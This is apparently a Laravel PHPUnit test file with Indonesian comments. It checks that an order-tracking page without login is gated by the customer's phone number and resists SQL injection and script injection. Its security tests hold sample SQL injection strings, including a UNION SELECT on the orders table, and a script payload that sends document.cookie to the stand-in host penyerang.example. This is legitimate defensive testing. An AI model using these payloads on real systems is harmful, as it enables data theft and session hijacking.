<?php

namespace Tests\Feature;

use App\Models\ChatPesanan;
use App\Models\TransaksiPesanan;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Testing\TestResponse;
use PHPUnit\Framework\Attributes\Test;
use Tests\TestCase;

/**
 * Uji pembuktian kepemilikan pesanan pada halaman lacak.
 *
 * Halaman lacak membuka nama pemesan, isi pesanan, dan percakapan dengan
 * outlet tanpa sistem login. Satu-satunya gerbangnya adalah nomor HP yang
 * sama dengan nomor saat memesan. Pengujian ini memastikan gerbang itu tidak
 * bisa dilewati dengan menebak nomor pesanan, memanipulasi angka, atau
 * menyisipkan permintaan ke kolom teks.
 */
class LacakPesananTest extends TestCase
{
    use RefreshDatabase;

    private function pesan(string $nomor, string $nama, string $noHp): TransaksiPesanan
    {
        return TransaksiPesanan::query()->create([
            'order_id' => $nomor,
            'nama_pemesan' => $nama,
            'no_hp' => $noHp,
            'kode_outlet' => 'dfccirebon',
            'total_bayar' => 20000,
            'metode_bayar' => 'QRIS',
            'detail_pesanan' => json_encode([['nama' => 'Dada', 'jumlah' => 2, 'harga' => 10000]]),
            'status_pesanan' => 'Sedang Disiapkan',
            'waktu_pesan' => now(),
        ]);
    }

    #[Test]
    public function riwayat_hanya_mengeluarkan_pesanan_dengan_nomor_yang_dibawa(): void
    {
        $punyaSaya = $this->pesan('DFC-011126-MILIK-SAYA', 'Tamu Rahasia', '081200000001');
        $punyaOrang = $this->pesan('DFC-011126-MILIK-ORANG', 'Korban Uji', '081200000002');

        $respons = $this->post('/tracking/riwayat', [
            'no_hp' => $punyaSaya->no_hp,
            'cari' => '1',
        ]);

        $respons->assertOk()->assertSee($punyaSaya->order_id);
        $respons->assertDontSee($punyaOrang->order_id);
        $respons->assertDontSee('Korban Uji');
    }

    /**
     * Panggil halaman lacak dengan daftar pertanyaan di belakang alamat.
     *
     * @param  array<string, string>  $param
     */
    private function lacak(string $alamat, array $param): TestResponse
    {
        return $this->get($alamat.'?'.http_build_query($param));
    }

    #[Test]
    public function halaman_detail_menolak_penonton_bukan_pemilik(): void
    {
        $this->pesan('DFC-011126-MILIK-SAYA', 'Tamu Rahasia', '081200000001');

        $this->lacak('/tracking/detail', [
            'id' => 'DFC-011126-MILIK-SAYA',
            'phone_key' => '081200000009',
        ])->assertStatus(403);

        // Nomor yang benar membuka halaman, termasuk gaya penulisannya.
        $this->lacak('/tracking/detail', [
            'id' => 'DFC-011126-MILIK-SAYA',
            'phone_key' => '+62 812-0000-0001',
        ])->assertOk()->assertSee('Tamu Rahasia');
    }

    #[Test]
    public function pemantauan_status_langsung_ikut_dijaga(): void
    {
        $this->pesan('DFC-011126-MILIK-SAYA', 'Tamu Rahasia', '081200000001');

        $this->lacak('/tracking/status-baru', ['id' => 'DFC-011126-MILIK-SAYA'])
            ->assertStatus(403);

        $this->lacak('/tracking/status-baru', [
            'id' => 'DFC-011126-MILIK-SAYA',
            'phone_key' => '081200000001',
        ])->assertOk()->assertJsonStructure(['status', 'lunas', 'balasan_baru']);

        $this->lacak('/tracking/status-baru', [
            'id' => 'DFC-011126-MILIK-SAYA',
            'phone_key' => '081200000002',
        ])->assertStatus(403);
    }

    #[Test]
    public function chat_tidak_bisa_disusupkan_ke_pesanan_orang_lain(): void
    {
        $this->pesan('DFC-011126-MILIK-SAYA', 'Tamu Rahasia', '081200000001');

        $this->post('/tracking/chat', [
            'order_id' => 'DFC-011126-MILIK-SAYA',
            'pesan' => 'Halo, pesanan saya mana?',
            'phone_key' => '081200000002',
        ])->assertStatus(403);

        $this->assertSame(0, ChatPesanan::query()->count());

        $this->post('/tracking/chat', [
            'order_id' => 'DFC-011126-MILIK-SAYA',
            'pesan' => 'Halo, pesanan saya mana?',
            'phone_key' => '081200000001',
        ])->assertRedirect();

        $this->assertSame(1, ChatPesanan::query()->count());
    }

    #[Test]
    public function sisipan_sql_di_formulir_lacak_tidak_membawa_data_siapa_pun(): void
    {
        $this->pesan('DFC-011126-MILIK-SAYA', 'Tamu Rahasia', '081200000001');

        foreach (["' OR '1'='1", "081200000001' --", "1' UNION SELECT order_id FROM transaksi_pesanan --"] as $isipan) {
            $respons = $this->post('/tracking/riwayat', ['no_hp' => $isipan, 'cari' => '1']);

            $respons->assertOk();
            $respons->assertDontSee('Tamu Rahasia');
            $respons->assertDontSee('SQLSTATE');
            $respons->assertDontSee('ORDER BY');
        }
    }

    #[Test]
    public function skrip_di_isi_chat_tidak_dicetak_di_halaman_lacak(): void
    {
        $pesanan = $this->pesan('DFC-011126-MILIK-SAYA', 'Tamu Rahasia', '081200000001');

        ChatPesanan::query()->create([
            'order_id' => $pesanan->order_id,
            'pengirim' => 'konsumen',
            'pesan' => "<script>document.location='//penyerang.example/?c='+document.cookie</script>Halo",
            'is_read' => false,
            'waktu' => now(),
        ]);

        $respons = $this->lacak('/tracking/detail', [
            'id' => $pesanan->order_id,
            'phone_key' => $pesanan->no_hp,
        ]);

        $respons->assertOk();
        $respons->assertDontSee('<script>document.location', false);
        $respons->assertSee('penyerang.example', false);
    }

    #[Test]
    public function nomor_pesanan_yang_tidak_ada_menghasilkan_galat_tanpa_bocor_isi(): void
    {
        $this->pesan('DFC-011126-MILIK-SAYA', 'Tamu Rahasia', '081200000001');

        $this->lacak('/tracking/detail', [
            'id' => 'DFC-011126-TIDAK-ADA',
            'phone_key' => '081200000001',
        ])->assertStatus(404)->assertDontSee('Tamu Rahasia');
    }
}
